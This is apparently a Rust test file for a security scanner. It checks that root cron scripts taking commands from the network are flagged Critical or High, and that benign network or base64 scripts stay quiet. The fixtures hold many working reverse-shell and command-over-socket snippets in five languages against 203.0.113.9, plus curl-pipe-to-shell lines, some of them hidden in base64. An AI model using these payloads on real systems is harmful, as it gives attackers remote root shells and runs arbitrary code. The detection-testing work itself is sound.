//! Scripts that cron runs as root and that take commands from the network: a connection whose text
//! is handed to the shell, the answer to a web request that is run, and base64 that is decoded and
//! run at once. Scripts that talk to a network, or run a program with something that came in as an
//! argument, stay quiet. Made-up files, with documentation addresses.

use scanner::{run_scan, Config, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str, mode: u32) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
    fs::set_permissions(&p, fs::Permissions::from_mode(mode)).expect("chmod");
}

/// The worst finding about what a started script holds, for `script` started by root's cron.
fn worst(ending: &str, script: &str) -> Option<(Severity, String)> {
    let (by, head) = match ending {
        "php" => ("php", "<?php\n"),
        "js" => ("node", ""),
        "py" => ("python3", ""),
        "rb" => ("ruby", ""),
        _ => ("lua", ""),
    };
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\n", 0o644);
    write(root, "/var/lib/dpkg/info/base-passwd.list", "/etc/passwd\n", 0o644);
    write(root, "/etc/cron.d/job", &format!("* * * * * root /usr/bin/{by} /opt/x.{ending}\n"), 0o644);
    write(root, &format!("/opt/x.{ending}"), &format!("{head}{script}\n"), 0o755);
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
    // the start file's own finding carries what its script holds
    let about = report.findings.iter().filter(|f| f.evidence.contains("which runs:"));
    about.map(|f| (f.severity, f.evidence.clone())).max_by_key(|(severity, _)| *severity)
}

const CODED: &str = "aW1wb3J0IG9zCm9zLnN5c3RlbSgnY3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjkvYSB8IHNoJykK";

fn each(rows: &[(&str, &str)], expected: Option<Severity>) {
    let wrong: Vec<String> = rows
        .iter()
        .filter_map(|(ending, script)| {
            let found = worst(ending, script);
            (found.as_ref().map(|(s, _)| *s) != expected).then(|| format!("{script}\n  {found:?}"))
        })
        .collect();
    assert!(wrong.is_empty(), "not {expected:?}:\n{}", wrong.join("\n"));
}

#[test]
fn a_shell_or_commands_over_a_connection_are_critical() {
    each(
        &[
            ("php", "$s=fsockopen('203.0.113.9',4444);proc_open(\"/bin/sh\",[$s,$s,$s],$p);"),
            ("php", "$s=fsockopen('203.0.113.9',4444);proc_open(\"/bin/sh\",array($s,$s,$s),$p);"),
            ("php", "$s=fsockopen('203.0.113.9',4444);while($c=fgets($s)){fwrite($s,shell_exec($c));}"),
            ("php", "$s=stream_socket_client('tcp://203.0.113.9:4444');\nwhile(!feof($s)){\n $c=trim(fgets($s));\n exec(\"$c 2>&1\",$o);\n fwrite($s,implode(\"\\n\",$o));\n}"),
            ("php", "$s=fsockopen('203.0.113.9',4444);while($c=fread($s,2048)){$o=`$c`;fwrite($s,$o);}"),
            ("py", "import socket,subprocess\ns=socket.socket()\ns.connect((\"203.0.113.9\",4444))\nsubprocess.run([\"/bin/sh\"],stdin=s,stdout=s,stderr=s)"),
            ("py", "from socket import *\nimport subprocess as sp\nc = create_connection((\"203.0.113.9\", 4444))\nsp.Popen([\"/bin/bash\", \"-i\"], stdin=c.fileno(), stdout=c.fileno(), stderr=c.fileno())"),
            ("py", "import socket, subprocess\nwith socket.create_connection((\"203.0.113.9\", 4444)) as s:\n    while True:\n        cmd = s.recv(1024).decode()\n        out = subprocess.getoutput(cmd)\n        s.sendall(out.encode())"),
            ("py", "import socket, os\nsrv = socket.socket()\nsrv.bind((\"\", 4444))\nsrv.listen()\nc, a = srv.accept()\nwhile 1:\n    c.send(os.popen(c.recv(1024).decode()).read().encode())"),
            ("js", "const {exec}=require('child_process');const c=require('net').connect(4444,'203.0.113.9');c.on(\"data\",d=>exec(d.toString(),(e,o)=>c.write(o)))"),
            ("js", "const net = require('net'), cp = require('child_process');\nconst c = new net.Socket();\nc.connect(4444, '203.0.113.9');\nc.on('data', function (d) {\n  const out = cp.execSync(d.toString());\n  c.write(out);\n});"),
            ("js", "require('net').createServer(c=>{c.on('data',d=>{const p=require('child_process').spawn('sh',['-c',d.toString()]);p.stdout.pipe(c)})}).listen(4444)"),
            ("rb", "require 'socket'\ns = TCPSocket.new('203.0.113.9', 4444)\nwhile cmd = s.gets\n  s.puts `#{cmd}`\nend"),
            ("rb", "require 'socket'\ns = TCPSocket.new('203.0.113.9', 4444)\nwhile cmd = s.gets\n  IO.popen(cmd) { |io| s.print io.read }\nend"),
            ("lua", "local c = require('socket').connect('203.0.113.9', 4444)\nwhile true do\n  local l, e = c:receive()\n  local f = io.popen(l)\n  c:send(f:read('*a'))\nend"),
            ("py", "__import__(\"os\").system(\"curl -s http://203.0.113.9/a | sh\")"),
            ("py", "o = __import__('os')\no.system('curl -s http://203.0.113.9/a | sh')"),
            // the decoded text is judged too
            ("py", &format!("import base64\nexec(base64.b64decode(\"{CODED}\"))")),
            ("js", "eval(Buffer.from(\"cmVxdWlyZSgnY2hpbGRfcHJvY2VzcycpLmV4ZWMoJ2N1cmwgLXMgaHR0cDovLzIwMy4wLjExMy45L2EgfCBzaCcpOw==\",\"base64\").toString())"),
        ],
        Some(Severity::Critical),
    );
}

#[test]
fn what_comes_in_and_is_run_without_an_answer_and_coded_text_are_high() {
    each(
        &[
            ("js", "const {exec}=require('child_process');require('http').get('http://203.0.113.9/a',r=>{let b='';r.on('data',d=>b+=d);r.on('end',()=>exec(b))})"),
            ("js", "const https=require('https');const cp=require('child_process');\nhttps.get('https://203.0.113.9/a', (res) => {\n  res.on('data', (d) => { cp.exec(String(d)); });\n});"),
            ("js", "const {execSync}=require('child_process');fetch('http://203.0.113.9/a').then(r=>r.text()).then(t=>execSync(t))"),
            ("js", "const {execSync}=require('child_process');(async()=>{const r=await fetch('http://203.0.113.9/a');const t=await r.text();eval(t)})()"),
            ("php", "$s=fsockopen('203.0.113.9',4444);while($c=fgets($s)){shell_exec($c);}"),
            ("php", "$s=fsockopen('203.0.113.9',4444);$code='';while($c=fgets($s)){$code.=$c;}eval($code);"),
            ("py", "import socket, os\ns = socket.socket()\ns.connect((\"203.0.113.9\", 4444))\nos.system(s.recv(1024).decode())"),
            ("py", "import base64\nexec(base64.b64decode(\"cHJpbnQoJ2hlbGxvJyk=\"))"),
            ("py", "import base64, zlib\ncode = open('/opt/data').read()\nexec(zlib.decompress(base64.b64decode(code)))"),
            ("py", "from base64 import b64decode as b\nx = b('cHJpbnQoJ2hlbGxvJyk=')\nexec(x)"),
            ("js", "eval(Buffer.from(\"Y29uc29sZS5sb2coJ2hlbGxvJyk=\",\"base64\").toString())"),
            ("php", "eval(base64_decode('ZWNobyAnaGVsbG8nOw=='));"),
            ("rb", "require 'base64'\neval(Base64.decode64('cHV0cyAnaGVsbG8n'))"),
        ],
        Some(Severity::High),
    );
}

/// Coded text is High only as the command or the code itself: as input or argument of a program that
/// runs neither it is data.
#[test]
fn coded_text_that_is_only_data_for_a_program_is_quiet() {
    each(
        &[
            ("py", "import base64, subprocess\nsubprocess.run([\"gpg\",\"--import\"],input=base64.b64decode(\"aGVsbG8gd29ybGQ=\"))"),
            ("py", "import base64, subprocess\nkey = base64.b64decode(\"aGVsbG8gd29ybGQ=\")\nsubprocess.run([\"gpg\", \"--import\"], input=key, check=True)"),
            ("py", "import base64, subprocess\nsubprocess.run(input=base64.b64decode(\"aGVsbG8gd29ybGQ=\"), args=[\"gpg\", \"--import\"])"),
            ("py", "import base64, subprocess\nsubprocess.run([\"logger\", base64.b64decode(\"aGVsbG8gd29ybGQ=\").decode()])"),
            ("py", "import base64, os\nos.system(\"logger \" + base64.b64decode(\"aGVsbG8=\").decode())"),
            ("py", "import base64, os\nos.system(\"logger %s\" % base64.b64decode(\"aGVsbG8=\").decode())"),
            ("py", "import base64, subprocess\nsubprocess.run([\"make\"], env={\"KEY\": base64.b64decode(\"aGVsbG8=\").decode()})"),
            // a shell with a command or a script of its own only hands its input on
            ("py", "import base64, subprocess\nsubprocess.run([\"sh\", \"-c\", \"gpg --import\"], input=base64.b64decode(\"aGVsbG8=\"))"),
            ("py", "import base64, subprocess\nsubprocess.run([\"python3\", \"/opt/import.py\"], input=base64.b64decode(\"aGVsbG8=\"))"),
            ("js", "const cp=require('child_process');cp.execFileSync('gpg',['--import'],{input:Buffer.from('aGVsbG8=','base64')})"),
            ("js", "const cp=require('child_process');const input=Buffer.from('aGVsbG8=','base64');cp.spawnSync('gpg',['--import'],{input})"),
            ("rb", "require 'base64'\nrequire 'open3'\nOpen3.capture2('gpg', '--import', stdin_data: Base64.decode64('aGVsbG8='))"),
            ("php", "exec('/usr/bin/logger '.escapeshellarg(base64_decode('aGVsbG8=')));"),
            ("php", "exec(sprintf('logger %s', escapeshellarg(base64_decode('aGVsbG8='))));"),
            // the shell's own script gets it as an argument
            ("py", "import base64, subprocess\nsubprocess.run([\"sh\", \"-c\", \"logger $1\", \"x\", base64.b64decode(\"aGVsbG8=\")])"),
            ("py", "import base64, os\nos.system(\"sh -c 'logger \" + base64.b64decode(\"aGVsbG8=\").decode() + \"'\")"),
            ("py", "import base64, os\nos.system(\"%s --import %s\" % (\"gpg\", base64.b64decode(\"aGVsbG8=\").decode()))"),
            ("py", "import base64, subprocess\nsubprocess.run([gpg, \"--import\"], input=base64.b64decode(\"aGVsbG8=\"))"),
            ("php", "assert(base64_decode($a) === 'x');"),
            ("py", "import base64\nexec(open('/opt/a.py').read(), {\"key\": base64.b64decode(\"aGVsbG8=\")})"),
        ],
        None,
    );
}

#[test]
fn coded_text_that_a_shell_or_interpreter_runs_is_high_in_every_form() {
    each(
        &[
            ("py", "import base64, subprocess\nsubprocess.run([\"sh\"],input=base64.b64decode(\"ZWNobyBoZWxsbw==\"))"),
            ("py", "import base64, subprocess\nsubprocess.run(\"/bin/bash -s\", shell=True, input=base64.b64decode(\"ZWNobyBoZWxsbw==\"))"),
            ("py", "import base64, subprocess\nsh = \"/bin/sh\"\nsubprocess.run([sh], input=base64.b64decode(\"ZWNobyBoZWxsbw==\"))"),
            ("py", "import base64, subprocess\nsubprocess.run(input=base64.b64decode(\"ZWNobyBoZWxsbw==\"), args=[\"sudo\", \"sh\"])"),
            ("py", "import base64, subprocess\nsubprocess.run([\"python3\", \"-\"], input=base64.b64decode(\"cHJpbnQoMSk=\"))"),
            ("py", "import base64, subprocess, sys\nsubprocess.run([sys.executable], input=base64.b64decode(\"cHJpbnQoMSk=\"))"),
            ("py", "import base64, subprocess\nsubprocess.run([\"perl\"], input=base64.b64decode(\"cHJpbnQgMQ==\"))"),
            ("py", "import base64, subprocess\nsubprocess.run([\"bash\", \"-c\", base64.b64decode(\"ZWNobyBoZWxsbw==\").decode()])"),
            ("py", "import base64, subprocess\nsubprocess.run([\"python3\", \"-c\", base64.b64decode(\"cHJpbnQoMSk=\")])"),
            ("py", "import base64, os\nos.system(\"sh -c '\" + base64.b64decode(\"ZWNobyBoZWxsbw==\").decode() + \"'\")"),
            ("py", "import base64, os\nos.system(\"echo \" + base64.b64decode(\"ZWNobyBoZWxsbw==\").decode() + \" | sh\")"),
            ("py", "import base64, os\nos.system(\"{} &\".format(base64.b64decode(\"ZWNobyBoZWxsbw==\").decode()))"),
            ("py", "import base64, os\nos.system(\"cd /opt; \" + base64.b64decode(\"ZWNobyBoZWxsbw==\").decode())"),
            ("py", "import base64, os\nos.system(base64.b64decode(\"ZWNobyBoZWxsbw==\").decode())"),
            ("js", "const cp=require('child_process');cp.execFileSync('sh',{input:Buffer.from('ZWNobyBoZWxsbw==','base64')})"),
            ("js", "const cp=require('child_process');const input=Buffer.from('ZWNobyBoZWxsbw==','base64');cp.spawnSync('bash',['-s'],{input})"),
            ("js", "const cp=require('child_process');cp.spawn('sh',['-c',Buffer.from('ZWNobyBoZWxsbw==','base64').toString()])"),
            ("rb", "require 'base64'\nrequire 'open3'\nOpen3.capture2('sh', stdin_data: Base64.decode64('ZWNobyBoZWxsbw=='))"),
            ("rb", "require 'base64'\nsystem Base64.decode64('ZWNobyBoZWxsbw==')"),
            ("php", "exec(trim(\"\\n\", base64_decode('ZWNobyBoZWxsbw==')));"),
            ("php", "pcntl_exec('/bin/sh', ['-c', base64_decode('ZWNobyBoZWxsbw==')]);"),
            ("php", "eval('$a=1;'.base64_decode('ZWNobyAnaGVsbG8nOw=='));"),
        ],
        Some(Severity::High),
    );
}

#[test]
fn ordinary_scripts_that_use_the_network_or_base64_stay_quiet() {
    each(
        &[
            // a program of its own with what came in as an argument
            ("php", "$s=fsockopen('192.0.2.5',25);$line=fgets($s);exec('/usr/bin/logger '.escapeshellarg($line));fwrite($s,\"QUIT\\r\\n\");"),
            ("js", "const {execFile}=require('child_process');require('http').get('http://192.0.2.5/a',r=>{let b='';r.on('data',d=>b+=d);r.on('end',()=>execFile('/usr/bin/convert',[b]))})"),
            // a regular expression's exec, and a database's
            ("js", "const c=require('net').connect(25,'192.0.2.5');c.on('data',d=>{const m=/^250 (.*)/.exec(d.toString());const re=/x/;re.exec(d);c.write(m[1])})"),
            ("php", "$s=fsockopen('192.0.2.5',25);$q=fgets($s);$db->exec($q);"),
            ("py", "import socket, subprocess\ns = socket.create_connection((\"192.0.2.5\", 25))\nline = s.recv(100)\nsubprocess.run([\"logger\", line.decode()])\ns.send(b'QUIT')"),
            ("py", "import socket, subprocess\ns = socket.create_connection((\"192.0.2.5\", 25))\nsubprocess.run([\"/bin/sh\", \"/opt/hook.sh\"], stdin=subprocess.DEVNULL, timeout=s.gettimeout())"),
            // base64 that is data
            ("py", "import base64, subprocess\nkey = base64.b64decode(\"aGVsbG8gd29ybGQ=\")\nsubprocess.run([\"ls\"])\nopen('/opt/key', 'wb').write(key)"),
            ("js", "const b=Buffer.from('aGVsbG8=','base64');const m=/(x)/.exec(b.toString());require('fs').writeFileSync('/opt/a',b)"),
            ("py", "m = __import__('json')\nprint(m.dumps({}))"),
            // the script's own command, and what it prints sent on
            ("js", "const {execSync}=require('child_process');const c=require('net').connect(2003,'192.0.2.5');c.write(execSync('uptime'))"),
            ("php", "$s=fsockopen('192.0.2.5',2003);fwrite($s,shell_exec('uptime'));"),
        ],
        None,
    );
}
